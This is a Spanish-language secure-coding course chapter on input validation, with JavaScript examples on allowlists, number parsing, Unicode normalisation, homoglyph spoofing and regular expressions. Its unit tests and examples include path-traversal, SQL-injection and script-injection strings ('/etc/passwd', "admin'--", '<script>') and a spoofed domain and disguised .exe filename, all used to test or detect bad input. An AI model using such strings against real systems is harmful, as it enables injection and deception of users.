# 13 · Validación de entrada

> Parte 2 del curso: **implementación**. Presenta: David A. Wheeler.

Una parte clave de implementar software seguro es **aceptar solo la entrada que se debe aceptar**. Este capítulo explica cómo validar la entrada, incluidos números y texto, la importancia de **reducir la superficie de ataque** y cómo **mejorar la disponibilidad** teniendo en cuenta las entradas.

> Limitar la entrada **no contrarresta todos los ataques**, pero en general hace que el software sea **más difícil de atacar**.

## Objetivos del capítulo

Al terminar, deberías poder:

1. Explicar los **fundamentos** de la validación de entrada.
2. Entender cómo **validar números**.
3. Analizar los problemas clave del **texto**, incluidos **Unicode** y la **configuración regional** (*locale*).
4. Usar **expresiones regulares** para validar texto.
5. Entender la importancia de **reducir la superficie de ataque**.
6. Explicar los **valores por defecto seguros** y el **arranque seguro**.
7. **Mejorar la disponibilidad** teniendo en cuenta las entradas.

## Fundamentos de la validación de entrada

Algunas entradas vienen de **usuarios no confiables**, y esas entradas (como mínimo) **deben validarse antes de usarse**.

### Por qué vale la pena

| Beneficio | Explicación |
| --- | --- |
| **Más difícil de atacar** | Si los datos inválidos no entran al programa, al atacante le cuesta mucho más explotarlo |
| **Menos bugs** | Muchos errores nacen de datos que el código no esperaba |
| **Programa más simple** | Si rechazas los datos mal formados **de inmediato**, no necesitas código extra para manejar esos casos especiales después: ahorras tiempo y reduces errores sutiles |

```js
// ✅ Validar en la frontera: el resto del código puede confiar en los datos
app.post('/cotizaciones', (req, res) => {
  if (!validarCotizacion(req.body)) return res.status(400).json({ error: 'Datos inválidos' });
  return crearCotizacion(req.body);   // aquí ya no hacen falta comprobaciones defensivas por todas partes
});
```

### ¿Y la entrada de usuarios de confianza?

También puede ser buena idea validarla: **incluso los usuarios de confianza se equivocan**, y detectar el error pronto hace el sistema más fiable. Pero hay debate sobre **cuánto** validar:

| A favor | En contra |
| --- | --- |
| Evita errores costosos, incluso de usuarios con experiencia | Si se dedica demasiado tiempo a validar entradas de confianza, se retrasa otro trabajo importante |
| | A veces los usuarios de confianza necesitan **flexibilidad** para hacer cosas inusuales ante imprevistos |

> **Recomendación:** cuando no lleve demasiado tiempo, haz **al menos algo** de validación también sobre la entrada de usuarios de confianza.

El curso se centra en validar la entrada de **usuarios no confiables**, pero las mismas técnicas sirven para la entrada de confianza.

### Primero: identifica todas las entradas

1. **Identifica todas las entradas** que pueden venir de usuarios potencialmente no confiables, para poder validar cada una.
2. Cuando sea posible, **elimina las entradas innecesarias** o haz imposible que un usuario no confiable las use. Es el principio de **reducir la superficie de ataque** de la Parte 1 ([nota 11](../11-diseno-seguro/README.md)).
3. **Valida con cuidado** cada entrada que quede.

En una API Express, las entradas no confiables están en muchos más sitios que el body:

| Entrada | Dónde está |
| --- | --- |
| Cuerpo de la petición | `req.body` |
| Parámetros de ruta | `req.params` (por ejemplo, el `:id` de `/cotizaciones/:id`) |
| Query string | `req.query` |
| Cabeceras y cookies | `req.headers`, `req.cookies` |
| Archivos subidos | Nombre, tipo y contenido |
| Mensajes de colas y webhooks | Lo que llega por BullMQ, RabbitMQ o un webhook externo |
| Respuestas de APIs de terceros | También son entrada que viene de fuera |

### La validación no se debe poder saltar

La validación de entrada es una **comprobación de seguridad**, así que debe ser **no evitable** (ver la sección de mediación completa de la [nota 11](../11-diseno-seguro/README.md)). Solo confía en ella si se ejecuta **en un entorno de confianza**.

Esto es especialmente importante con **JavaScript**: como corre en el navegador, es fácil mandar las comprobaciones al cliente y **olvidar que el atacante controla su propio navegador**.

> ⚠️ Toda validación hecha en un entorno no confiable **no es de fiar**. Si tu servidor es de confianza y el cliente no, **todas las comprobaciones relevantes para la seguridad deben hacerse en el servidor**.

## Allowlist vs denylist

El objetivo de validar es **aceptar solo datos con el formato correcto y esperado**. Define qué es legal **de la forma más estrecha razonable** y **rechaza todo lo que no encaje**.

| | **Allowlist** (lista de permitidos) | **Denylist** (lista de prohibidos) |
| --- | --- | --- |
| **Qué hace** | Define **qué es legal** y, por implicación, **rechaza todo lo demás** | Intenta identificar **qué es ilegal** y rechazar solo esos casos |
| **Sinónimos** | *Goodlisting*, *whitelisting* (nombre histórico) | *Badlisting*, *blacklisting* (nombre histórico) |
| **Si se te olvida un caso** | Rechazas algo válido: recibes un **reporte de bug** y el software **falla de forma segura** | Aceptas algo malicioso: **una oportunidad para el atacante** |
| **Dificultad** | Suele ser **mucho más fácil** decir qué se permite | Es muy difícil enumerar **todo** lo malo |
| **Veredicto** | ✅ **Úsalo** | ❌ Normalmente es un **error**: lleva a vulnerabilidades |

> Solo en casos **raros**, cuando puedes estar **absolutamente seguro** de haber listado todas las entradas malas posibles, una denylist es aceptable. En general, **da problemas**.

```js
// ❌ Denylist: intenta bloquear lo "peligroso"… y siempre se escapa algo
function nombreValido(nombre) {
  return !nombre.includes('<script>') && !nombre.includes("'") && !nombre.includes('--');
  // ¿Y "<SCRIPT>", "<img onerror=...>", "<script", ...?
}

// ✅ Allowlist: define exactamente qué se acepta; todo lo demás se rechaza
function nombreValido(nombre) {
  return /^[\p{L} '-]{1,100}$/u.test(nombre);   // solo letras, espacios, apóstrofo y guion; de 1 a 100 caracteres
}
```

La buena noticia: añadir validación de entrada **suele llevar poco tiempo** y hace el programa más difícil de atacar **de inmediato**. Decidir una respuesta amigable ante una entrada inválida puede costar, pero cuesta menos que sufrir un ataque exitoso.

### Ataca tu propia allowlist

Aunque la validación se hace con una allowlist, **sí conviene identificar valores ilegales**: sirven como **pruebas** para comprobar que tu validación es completa. Algunas pruebas puedes hacerlas mentalmente, pero **al menos unas cuantas deberían estar en tus tests automáticos**.

Valores ilegales comunes que tu filtro probablemente debe rechazar (según el tipo de entrada):

| Valor ilegal | Por qué es peligroso |
| --- | --- |
| La cadena **vacía** `""` | Casos límite que el código no espera |
| `.`, `..`, `../` | Recorrido de directorios (*path traversal*) |
| Cualquier cosa que **empiece por `/` o `.`** | Rutas absolutas y archivos ocultos |
| Cualquier cosa **con `/` o `&` dentro** | Rutas y separadores de parámetros |
| **Metacaracteres** comunes: `;` `'` `"` `<` | Inyección SQL, de comandos o de HTML |
| **Caracteres de control**, sobre todo **NUL** (`\0`) y el **salto de línea** | Cortan cadenas o inyectan líneas (por ejemplo, en logs o cabeceras) |
| **Texto donde se esperan números** | Errores de conversión |
| Entradas **muy, muy largas** | Consumo de memoria, denegación de servicio |

```js
// usuario.test.js — Jest: la allowlist debe rechazar todos los valores ilegales típicos
const usuarioValido = (u) => typeof u === 'string' && /^[a-z0-9_]{3,30}$/.test(u);

test.each([
  '', '.', '..', '../', '/etc/passwd', '.oculto', 'a/b', 'a&b',
  "admin'--", 'a;b', '"x"', '<script>', 'nul\0byte', 'salto\nlinea',
  'x'.repeat(10_000),
])('rechaza %p', (valor) => {
  expect(usuarioValido(valor)).toBe(false);
});

test.each(['santiago', 'user_01', 'abc'])('acepta %p', (valor) => {
  expect(usuarioValido(valor)).toBe(true);
});
```

### Herramientas: fuzzers

Más adelante el curso ve herramientas de análisis de seguridad. Una de ellas son los **fuzzers**, que generan **muchísimas entradas maliciosas** para, entre otras cosas, probar la calidad de tu validación.

Pero **no garantizan** encontrar todos los problemas: primero **implementa la validación con cuidado**, y después usa las herramientas para encontrar lo que se te haya escapado.

### Allowlist > denylist

> 💡 **Define siempre qué es válido; nunca intentes predecir todos los casos inválidos.** Haz el patrón de la allowlist **lo más estrecho posible**, incluida una **longitud máxima** (y mínima, si tiene sentido).

> 🗒️ **Nota del curso:** la validación de entrada incorrecta es tan común que está en el CWE Top 25 (n.º 3 en 2019 y n.º 4 en 2021): [**CWE-20**](https://cwe.mitre.org/data/definitions/20.html) (*Improper Input Validation*).

## Validación según el tipo de dato

La validación puede tomar muchas formas, pero el objetivo es siempre el mismo: **comprobar cada dato contra lo esperado y rechazar todo lo que no lo sea**.

¿Cómo se hace una validación con allowlist (un patrón lo más estrecho posible)? **En cada entrada**, y **lo que se comprueba depende del tipo de dato**: un número, un texto, una fecha o un JSON tienen reglas distintas, pero **todas las entradas se validan**.

### Validar números

Una entrada muy común es una **secuencia de caracteres que representa un número**. Normalmente se comprueba que esté **entre un mínimo y un máximo**.

| Regla | Detalle |
| --- | --- |
| **Comprueba el rango después de convertir** | Conviene revisar algo antes de convertir el texto a número, pero el **rango** se comprueba **después**, para asegurar que el resto del programa **solo vea ese número si está en un rango válido** |
| **Mínimos habituales: 0 y 1** | Piensa siempre cuál es el mínimo real |
| **Si debe ser entero, exige que sea entero** | Y rechaza todo lo demás |
| **Guárdalo en un tipo lo más estrecho posible** | Tipo entero si es entero, sin signo si no admite negativos… Depende del lenguaje: **JavaScript no tiene tipo sin signo** |
| **Evita aceptar coma flotante** de usuarios no confiables | Si no hay más remedio, cuidado con sus casos especiales: **NaN**, **infinitos**, **cero negativo**, **underflow** y **overflow**. Por ejemplo, **NaN no es igual a ningún valor, ni siquiera a sí mismo** |

> *"Solo se permite un entero entre 0 y 200, ambos incluidos"* es un ejemplo de **allowlist**: defines qué se permite y todo lo demás se rechaza.

#### Las trampas de los números en JavaScript

| Expresión | Resultado | El problema |
| --- | --- | --- |
| `Number("")` | `0` | Un campo vacío se convierte en un **cero válido** |
| `Number(" 12 ")` | `12` | Acepta espacios alrededor |
| `parseInt("12abc", 10)` | `12` | **Ignora la basura** del final |
| `Number("1e3")` | `1000` | Acepta notación científica |
| `Number("0x10")` | `16` | Acepta hexadecimal |
| `Number("abc")` | `NaN` | Y `NaN === NaN` es **`false`** |
| `Number("Infinity")` | `Infinity` | Un "número" que no termina nunca |
| `Object.is(-0, 0)` | `false` | Existe el cero negativo (aunque `-0 === 0` sea `true`) |
| `2 ** 53 + 1 === 2 ** 53` | `true` | Por encima de `Number.MAX_SAFE_INTEGER` se pierde precisión |

#### Validación con allowlist (probada)

```js
// Acepta solo enteros escritos de forma "limpia" y dentro del rango [min, max]
function parseEnteroEnRango(texto, min, max) {
  // 1. Antes de convertir: solo dígitos, signo opcional, sin ceros a la izquierda ni "-0"
  if (typeof texto !== 'string' || !/^(0|-?[1-9][0-9]{0,14})$/.test(texto)) return null;

  // 2. Convertir
  const n = Number(texto);

  // 3. Después de convertir: entero seguro y dentro del rango
  if (!Number.isSafeInteger(n) || n < min || n > max) return null;
  return n;
}

parseEnteroEnRango('150', 0, 200);    // 150
parseEnteroEnRango('201', 0, 200);    // null (fuera de rango)
parseEnteroEnRango('12abc', 0, 200);  // null
parseEnteroEnRango('', 0, 200);       // null
parseEnteroEnRango('1e3', 0, 200);    // null
parseEnteroEnRango('12.5', 0, 200);   // null
parseEnteroEnRango('-0', 0, 200);     // null
```

Con JSON Schema (ver más abajo) la misma regla es `{ "type": "integer", "minimum": 0, "maximum": 200 }`.

### Usar librerías de validación

A veces la entrada es **texto con un formato estándar** y ya existe una librería que lo valida. Por ejemplo, la mayoría de los lenguajes tienen algo para comprobar el formato de un **email**. **Si tienes una librería en la que puedas confiar, úsala.**

```js
const validator = require('validator');
validator.isEmail('santiago@ejemplo.com');   // true
validator.isEmail('no-es-un-email');         // false
```

#### Configúralas de la forma más estrecha posible

Algunas librerías necesitan configuración. Igual que con la allowlist: **configúralas para que sean lo más restrictivas posible**.

**Ejemplo: aceptar HTML.** Limítalo a **solo las etiquetas y atributos que necesitas**. Muchas veces bastan unas pocas:

| Permitido | Para qué |
| --- | --- |
| `<i>`, `<b>` | Cursiva y negrita |
| `<a>` con el atributo `href` | Enlaces (y a dónde apuntan) |
| Atributo `id` | Que otros puedan referirse a un punto concreto |

Así, cuando un atacante intente meter otras etiquetas (por ejemplo, un `<script>` malicioso), **el validador simplemente no las aceptará**.

```js
const sanitizeHtml = require('sanitize-html');

const limpio = sanitizeHtml(htmlDelUsuario, {
  allowedTags: ['b', 'i', 'a'],
  allowedAttributes: { a: ['href', 'id'] },
  allowedSchemes: ['https'],               // nada de href="javascript:..."
});
```

> `sanitize-html` **elimina** lo que no está permitido en vez de rechazar toda la entrada. Si prefieres **rechazar** (más estricto, como sugiere el curso), compara el resultado con el original y devuelve error si cambió.

#### Estructuras compuestas: extraer y validar cada parte

Algunos formatos son **estructuras compuestas** que contienen muchos otros datos: **JSON, XML, CSV**…

1. Usa una **librería de confianza** para analizar el formato y **extraer** las partes que necesitas.
2. **Valida cada parte** por separado: si extraes un número, comprueba su rango; si es texto, valida el texto.

Tarde o temprano, toda estructura compuesta se descompone en **valores concretos**, normalmente **números o texto**.

#### ¿Y si no hay librería?

Muchos programas necesitan validar campos de texto cuyas reglas **no están en ninguna librería**. Para eso hay herramientas como las **expresiones regulares**, pero antes hace falta entender el texto, **Unicode** y la **configuración regional** (*locale*).

> Al usar librerías de validación, **configúralas siempre de la forma más estrecha posible**: acepta solo los formatos, etiquetas y atributos que tu programa de verdad necesita.

## Texto, Unicode y configuración regional

Con frecuencia recibes **texto** como entrada, directamente o dentro de una estructura más grande. Aquí, texto es simplemente **una secuencia de caracteres**.

Si viene de una fuente no confiable, hay que validarlo con cuidado, y para eso primero hay que entender **qué es realmente el texto**. Sorprende cuántos desarrolladores nunca aprendieron mucho sobre texto, aunque es uno de los tipos de datos más comunes.

> ⚠️ Incluso pequeños malentendidos sobre cómo se representa el texto pueden causar **fallos de validación**, **bugs de seguridad** o **interpretaciones distintas** entre sistemas.

### Unicode: un número para cada carácter

Las computadoras no manejan caracteres directamente: hay que **asignarle un número a cada carácter**. Durante años cada idioma tuvo su propio conjunto de caracteres con asignaciones distintas, y eso fue una **pesadilla de interoperabilidad**.

Hoy, en la gran mayoría de los casos, se usa **Unicode** (e ISO/IEC 10646), que define un **conjunto universal de caracteres** (UCS) donde cada carácter tiene un número único: su **punto de código** (*code point*). Por ejemplo, la "A" mayúscula es el **65**.

> 💡 Gracias a esos puntos de código universales, sistemas de todo el mundo pueden intercambiar texto de forma consistente, sea inglés, árabe, chino o emojis.

### El error de los 16 bits

Al principio se pensó que **16 bits** bastarían para identificar todos los caracteres. Era un error, y en **1996** se cambió: ahora se usan **21 bits**.

Por culpa de ese error, algunos lenguajes tienen un tipo "carácter" de **solo 16 bits** (por ejemplo, el `char` de Java). Un dato de 16 bits no puede guardar por sí solo cualquier carácter de 21 bits, así que en esos lenguajes y APIs **un "carácter" a veces es solo la mitad de un carácter real**.

**JavaScript también tiene este problema**: sus cadenas son secuencias de unidades de 16 bits (UTF-16).

| Expresión | Resultado | Qué significa |
| --- | --- | --- |
| `'A'.codePointAt(0)` | `65` | El punto de código de "A" |
| `'😀'.length` | `2` | `length` cuenta **mitades** de 16 bits, no caracteres |
| `[...'😀'].length` | `1` | Recorrer con `...` sí cuenta caracteres reales |
| `'😀'.codePointAt(0)` | `128512` (`0x1F600`) | El punto de código real, de más de 16 bits |
| `'😀'.slice(0, 1)` | `'\ud83d'` | Cortar con `slice` puede dejar **medio carácter** inválido |

> Consecuencia para la validación: si limitas un campo con `texto.length <= 100`, estás contando unidades de 16 bits, no caracteres. Y cortar texto con `slice` o `substring` puede partir un carácter por la mitad.

### Codificaciones (*encodings*)

Para intercambiar texto con esas asignaciones hace falta una **codificación**: la forma de convertir los puntos de código en bytes. Hay cinco estándar para Unicode:

| Codificación | Formas | Notas |
| --- | --- | --- |
| **UTF-8** | Una sola | ✅ **Úsala, salvo que tengas una razón para no hacerlo**. Es la de la web, JSON y la mayoría de APIs |
| **UTF-16** | *Big-endian* y *little-endian* | Usa 2 o 4 bytes por carácter |
| **UTF-32** | *Big-endian* y *little-endian* | Usa 4 bytes por carácter |

- Si no sabes si el receptor espera *big-endian* o *little-endian*, añade al principio del texto una **marca de orden de bytes** (**BOM**, *byte order marker*).
- Si **recibes** UTF-16 o UTF-32, tu aplicación **debe comprobar** si trae BOM.

En UTF-8 cada carácter ocupa entre 1 y 4 bytes: `Buffer.from('ñ').length` es `2` y `Buffer.byteLength('😀')` es `4`.

### No todas las secuencias de bytes son válidas

> 💡 **Clave para la validación:** algunas secuencias de bytes **no son válidas** en una codificación. Al validar la entrada hay que asegurarse de que los datos **sean válidos para la codificación que esperas**.

En Node, por defecto, los bytes UTF-8 inválidos **no dan error**: se reemplazan en silencio por el carácter de sustitución `�`. Para **rechazarlos**, usa `TextDecoder` con `fatal: true`:

```js
const bytes = Buffer.from([0x48, 0x6f, 0x6c, 0x61, 0xff]);   // "Hola" + un byte inválido

bytes.toString('utf8');                                      // 'Hola�'  → se cuela en silencio

new TextDecoder('utf-8', { fatal: true }).decode(bytes);     // lanza TypeError: datos mal codificados
```

### Configuración regional (*locale*)

Interpretar caracteres es más complicado de lo que parece, y mucho depende del **locale**: define el **idioma** del usuario, su **país o región**, sus preferencias de interfaz y probablemente la **codificación**. En Unix/Linux, por ejemplo, el inglés de Australia con UTF-8 es `en_AU.UTF-8`.

El locale afecta a cómo se interpretan los caracteres:

| Aspecto | Cómo influye el locale | Ejemplo en JavaScript |
| --- | --- | --- |
| **Ordenación** (*collation*) | Define el orden de los caracteres; las letras con tilde se agrupan distinto según el idioma | `sort()` deja `'árbol'` **después** de `'zorro'`; con `Intl.Collator('es')` queda junto a `'arbol'`. En sueco la `ä` va **después** de la `z`; en alemán, junto a la `a` |
| **Clasificación de caracteres** | Qué cuenta como "letra". `A-Za-z` cubre todas las letras **solo** en locales ASCII (como `C` o POSIX) | `/^[A-Za-z]+$/` **rechaza** `'Muñoz'`; `/^\p{L}+$/u` lo acepta |
| **Mayúsculas y minúsculas** | La correspondencia cambia según el idioma, y no siempre es uno a uno | `'ß'.toUpperCase()` da `'SS'`: ¡pasa de 1 a 2 caracteres! |

Si quieres que el programa interprete el texto **igual en todos los sistemas**, usa el locale **"C" (POSIX)**. Ojo: puede **no coincidir** con el idioma o el orden que espera el usuario.

### El problema de la "i" turca

> 💡 La conversión entre mayúsculas y minúsculas es especialmente delicada: algunos idiomas no las tienen, y en los que sí, **la correspondencia cambia según el locale**. La mayúscula de una letra **no es fija**.

En el alfabeto turco (y otras lenguas túrquicas), la **i con punto** y la **ı sin punto** son **letras distintas**, cada una con su mayúscula y su minúscula:

| Letra | Inglés | Turco |
| --- | --- | --- |
| `i` → mayúscula | `I` | `İ` (I mayúscula **con punto**) |
| `I` → minúscula | `i` | `ı` (i minúscula **sin punto**) |

En locales como el turco, **"i" e "I" no son iguales** en una comparación que ignore mayúsculas. Esto ha causado **vulnerabilidades reales**:

```js
// Un control que compara en minúsculas "según el idioma del usuario"…
'ADMIN'.toLocaleLowerCase('tr');                 // 'admın'  (con ı sin punto)
'ADMIN'.toLocaleLowerCase('tr') === 'admin';     // false → el control falla

'i'.localeCompare('I', 'en', { sensitivity: 'base' });   // 0 → iguales en inglés
'i'.localeCompare('I', 'tr', { sensitivity: 'base' });   // 1 → distintos en turco
```

> ⚠️ Si quieres saber si dos textos son **equivalentes ignorando mayúsculas**, llama a una rutina que lo haga y **dale el locale que debe usar**. Para identificadores internos (roles, comandos, claves), usa una conversión **independiente del idioma** (`toLowerCase()` sin locale) o, mejor, compara valores exactos.

### Equivalencia y normalización Unicode

Muchos programadores suponen que si dos secuencias de puntos de código son distintas, son textos distintos. Para algunos usos está bien, pero **para otros es el modelo mental equivocado**, incluso en comparaciones que distinguen mayúsculas.

Unicode tuvo que ser **compatible con estándares anteriores**, y eso trajo complicaciones: **secuencias distintas de puntos de código pueden verse idénticas** aunque sus bytes sean diferentes.

#### Equivalencia canónica

Algunas secuencias deberían considerarse **equivalentes**: siempre deberían **verse iguales**, aunque tengan valores distintos.

| Secuencia A | Secuencia B | ¿`A === B` en JavaScript? |
| --- | --- | --- |
| `U+006E` (n) + `U+0303` (tilde combinable) | `U+00F1` (ñ) | `false` (aunque las dos se ven como "ñ") |
| `U+00C5` (letra Å) | `U+212B` (símbolo del ángstrom Å) | `false` |

#### Compatibilidad

Otras secuencias **se ven distintas** pero tienen **el mismo significado**, como las ligaduras tipográficas:

| Secuencia A | Secuencia B | Relación |
| --- | --- | --- |
| `U+FB00` (ligadura tipográfica "ﬀ") | `U+0066 U+0066` ("ff", dos letras f) | **Compatibles**, pero **no equivalentes** |

> Las cadenas **equivalentes siempre son compatibles**, pero las **compatibles no siempre son equivalentes**.

#### Las cuatro formas de normalización

Como esto es un lío, Unicode define la **normalización**: convierte las secuencias equivalentes o compatibles en **exactamente la misma secuencia**.

| Forma | Qué hace | Ejemplo |
| --- | --- | --- |
| **NFD** (descomposición canónica) | Descompone por equivalencia canónica y ordena los caracteres combinables | `ñ` → `n` + `◌̃` |
| **NFC** (composición canónica) | Descompone y **recompone** por equivalencia canónica | `n` + `◌̃` → `ñ`; ángstrom → `Å` |
| **NFKD** (descomposición por compatibilidad) | Descompone **por compatibilidad** y ordena los combinables | `ﬀ` → `ff` (descompuesto) |
| **NFKC** (composición por compatibilidad) | Descompone por compatibilidad y recompone por equivalencia canónica | `ﬀ` → `ff`; `ａｄｍｉｎ` (ancho completo) → `admin` |

```js
const a = 'ñ';   // n + tilde combinable
const b = 'ñ';    // ñ
a === b;                                     // false
a.normalize('NFC') === b.normalize('NFC');   // true

'ﬀ'.normalize('NFC');    // 'ﬀ'  → NFC no toca la ligadura
'ﬀ'.normalize('NFKC');   // 'ff' → NFKC sí la convierte

'ａｄｍｉｎ'.normalize('NFKC') === 'admin';   // true
```

#### Qué importa para la seguridad

- Desde el punto de vista de la seguridad, **normalmente da igual qué forma uses**.
- Pero si vas a comprobar si dos cadenas son iguales, **usa siempre la misma forma** en ambas.
- Una vez normalizada una cadena, en general **no se puede recuperar la secuencia original exacta**.

```js
// Ejemplo: evitar dos usuarios que "se ven iguales" pero son cadenas distintas
function claveDeUsuario(nombre) {
  return nombre.normalize('NFKC').toLowerCase();   // misma forma siempre, antes de comparar o guardar
}
// 'ａｄｍｉｎ' y 'admin' producen la misma clave → el registro del segundo se rechaza como duplicado
```

### Suplantación visual (*visual spoofing*)

La **suplantación visual** ocurre cuando el usuario **confunde dos cadenas distintas** porque se ven iguales. Los atacantes la usan como parte de sus ataques.

#### Incluso en ASCII

| Se confunde | Con |
| --- | --- |
| El dígito `0` | La letra mayúscula `O` |
| El dígito `1` | La letra minúscula `l` |
| La secuencia `rn` | La letra `m` |

Ejemplo: un atacante crea el dominio malicioso **`paypa1.com`** en lugar de `paypal.com`. La mayoría de los usuarios de alfabetos latinos conocen estos trucos, y muchas fuentes tipográficas los hacen más distinguibles.

#### Más allá de ASCII

| Técnica | Qué es | Ejemplo |
| --- | --- | --- |
| **Descomposición** | Secuencias de bytes distintas que forman la misma letra | `ƶ` como `z` + `U+0335` (trazo corto superpuesto) o como `U+01B6` |
| **Mezcla de alfabetos** (*mixed-script*) | Letras de alfabetos distintos que se ven igual | La **ómicron griega** `ο` y la **o latina** `o`; la **a cirílica** `а` y la **a latina** `a` |
| **Mismo alfabeto** (*same-script*) | Caracteres que simplemente se parecen | Guion-menos `-` (`U+002D`) y guion `‐` (`U+2010`) |
| **Texto bidireccional** | Unicode tiene marcas para indicar la dirección (algunos idiomas se escriben de derecha a izquierda) | `olleh` rodeado de marcas de derecha a izquierda **se ve como** `hello` |

#### Cómo se ve en la práctica

```js
const legitimo = 'paypal.com';
const falso    = 'pаypal.com';     // con "а" cirílica: se ve idéntico

legitimo === falso;                          // false
falso.normalize('NFKC') === legitimo;        // false → la normalización NO lo arregla
require('node:url').domainToASCII(falso);    // 'xn--pypal-4ve.com' → en punycode se delata

// Detectar mezcla de alfabetos en un identificador
const mezclaAlfabetos = (s) => /\p{Script=Latin}/u.test(s) && /\p{Script=Cyrillic}|\p{Script=Greek}/u.test(s);
mezclaAlfabetos('gοogle');            // true (ómicron griega)

// Detectar caracteres de control bidireccional (por ejemplo, en nombres de archivo)
const tieneBidi = (s) => /[‎‏‪-‮⁦-⁩]/.test(s);
tieneBidi('factura‮txt.exe');         // true → se mostraría como "facturaexe.txt"
```

> Matiz comprobado: en el ejemplo de `ƶ`, la normalización **no** unifica las dos formas, porque `U+01B6` no tiene descomposición canónica en Unicode. Lo mismo pasa con los dos guiones. La normalización ayuda en casos como `n` + tilde frente a `ñ`, pero **no resuelve todos los parecidos**.

> Contrarrestar la suplantación visual en general es **muy difícil**. Normalizar y usar fuentes que distingan bien los caracteres **no siempre basta**, pero a veces ayuda mucho. Para identificadores críticos (usuarios, dominios, nombres de archivo), lo más seguro es una **allowlist estrecha**: por ejemplo, solo `[a-z0-9_]`.

## Validar texto

Con lo visto sobre el texto, ya se puede validar. En casi todos los casos, el texto de una fuente no confiable necesita **al menos dos comprobaciones**:

| # | Comprobación | Detalle |
| --- | --- | --- |
| **1** | **Validar la codificación** | Salvo que haya una razón para otra cosa, usa **UTF-8**: soporta los alfabetos de prácticamente cualquier idioma, es compatible con ASCII y está ampliamente soportado. Pero **no toda secuencia de bytes es UTF-8 válido**, y muchas vulnerabilidades vienen de sistemas que aceptaron secuencias inválidas de un atacante. **Es extremadamente importante validarlo** |
| **2** | **Comprobar la longitud** | Si hay mínimo y máximo, que la entrada esté dentro. Muchos sistemas ponen un **máximo** simplemente para que el atacante no pueda enviar cantidades absurdas de datos |

```js
// Las dos comprobaciones básicas (probado)
function validarTexto(bytes, { min = 1, max = 100 } = {}) {
  let texto;
  try {
    texto = new TextDecoder('utf-8', { fatal: true }).decode(bytes);   // 1. UTF-8 válido
  } catch {
    return null;
  }
  const largo = [...texto].length;          // 2. longitud en caracteres reales (no unidades de 16 bits)
  if (largo < min || largo > max) return null;
  return texto;
}

validarTexto(Buffer.from('Santiago Mejía Oquendo'));   // 'Santiago Mejía Oquendo'
validarTexto(Buffer.from([0x48, 0x69, 0xff]));         // null (UTF-8 inválido)
validarTexto(Buffer.from(''));                          // null (muy corto)
```

> En Express, `express.json()` ya decodifica el cuerpo como UTF-8. Aun así, limita el tamaño (`express.json({ limit: '10kb' })`) y valida la longitud de cada campo.

### El caso difícil: nombres de personas

A veces es muy difícil comprobar mucho más. Los **nombres de personas** son especialmente complicados si hay que admitir nombres de cualquier cultura:

- ¿Va primero el **nombre** o el **apellido**?
- En algunas culturas **no hay apellido**, o no hay nombre de pila.
- Los nombres pueden tener **espacios**, incluso dentro de un solo nombre o apellido (como "María José" o "de la Cruz").
- No hay garantía de que usen solo caracteres latinos o chinos.

Más ejemplos en [*Falsehoods Programmers Believe About Names - With Examples*](https://shinesolutions.com/2018/01/08/falsehoods-programmers-believe-about-names-with-examples/), de Tony Rogers (2018).

> Para nombres, suele bastar con **UTF-8 válido + longitud razonable + sin caracteres de control**. Una regla demasiado estricta (por ejemplo, `[A-Za-z]`) rechaza a personas reales: recuerda que rechaza "Mejía".

### Reglas adicionales

Muchas veces el texto debe cumplir **reglas propias**, que dependen de cada campo.

**Caso simple: una lista corta de valores permitidos.** Guarda los valores permitidos (por ejemplo, en un `Set`) y comprueba que la entrada sea uno de ellos.

```js
const ESTADOS = new Set(['borrador', 'emitida', 'anulada']);
ESTADOS.has(req.body.estado);   // true solo si es exactamente uno de los permitidos
```

**El resto:** entradas con reglas que no son una simple lista:

| Tipo de dato | Ejemplo |
| --- | --- |
| Fechas | `2026-12-01` |
| Horas | `10:42` |
| Referencias de producto | `PRD-00123` |
| Teléfonos | `+57 300 123 4567` |
| Ubicaciones | Códigos postales, direcciones |
| Y muchos más | Placas de vehículo, números de póliza… |

Hace falta una forma sencilla de **describir esas reglas**, y la herramienta habitual son las **expresiones regulares**.

## Introducción a las expresiones regulares

Una **expresión regular** (*regex*) es una secuencia de caracteres que define un **patrón de texto**. Casi todos los lenguajes tienen soporte incorporado o una librería fácil de conseguir, así que es sencillo empezar a usarlas.

Nacieron para **buscar texto**, pero hoy se usan mucho para comprobar si un texto **cumple un patrón**. Hay muchas implementaciones, pero como vienen de la misma raíz, **tienen mucho en común**.

### Reglas básicas

| Regla | Significado | Ejemplo (probado en JavaScript) |
| --- | --- | --- |
| **Letras y dígitos** | Una letra o un dígito coincide consigo mismo. Por defecto, **distingue mayúsculas** (normalmente es lo que quieres) | `/d/` coincide con `"d"`, no con `"D"` |
| **Conjunto de caracteres** `[...]` | Uno de los caracteres del conjunto, en esa posición | `/[brt]/` coincide con `"b"`, `"r"` o `"t"` |
| **Cualquier carácter** `.` | Un carácter cualquiera (quizá salvo el salto de línea). Para un punto literal, escápalo: `\.` | `/c.t/` coincide con `"cat"`; `/c\.t/` solo con `"c.t"` |
| **Secuencias** | Las reglas se escriben una tras otra | `/ca[brt]/` coincide con `"cab"`, `"car"` y `"cat"` |
| **Búsqueda en cualquier parte** | Por defecto, el patrón se busca **en cualquier lugar** de la cadena | `/ca[brt]/` **también** coincide con `"abdicate"` (contiene `"cat"`) ⚠️ |
| `*` | 0 o más veces | `/a*b*x/` coincide con `"aabx"`, `"bbbx"` y `"abx"`, pero **no** con `"aabb"` |
| `+` | 1 o más veces | `/^a+$/` **no** acepta la cadena vacía |
| `?` | 0 o 1 vez | `/colou?r/` coincide con `"color"` y `"colour"` |
| **Grupos** `( )` | Agrupan para aplicar un cuantificador | `/f(abc)*d/` coincide con `"fd"` y `"fabcabcd"`, no con `"fabd"` |
| **Sin distinguir mayúsculas** | Con una opción (`i` en JavaScript) | `/hola/i` coincide con `"HOLA"` |

> ⚠️ La regla de "búsqueda en cualquier parte" es **clave para la seguridad**: si validas con `/ca[brt]/`, también aceptas `"abdicate"`. Para validar hay que **anclar** el patrón al principio y al final (`^` y `$`): `/^ca[brt]$/` rechaza `"abdicate"`. Es justo el tema de la siguiente unidad.

### Sin distinguir mayúsculas: cuidado con el idioma

Si usas comparaciones que no distinguen mayúsculas, **ten en cuenta el locale**, porque cada idioma tiene sus reglas:

- En alemán, la minúscula `ß` equivale a la mayúscula `SS`.
- A veces conviene una comparación **solo ASCII**, que compara `A–Z` con `a–z` sin aplicar reglas del idioma.

### Para profundizar

- Libro: [*Mastering Regular Expressions*, 3.ª edición](https://www.oreilly.com/library/view/mastering-regular-expressions/0596528124/), de Jeffrey Friedl (2006).
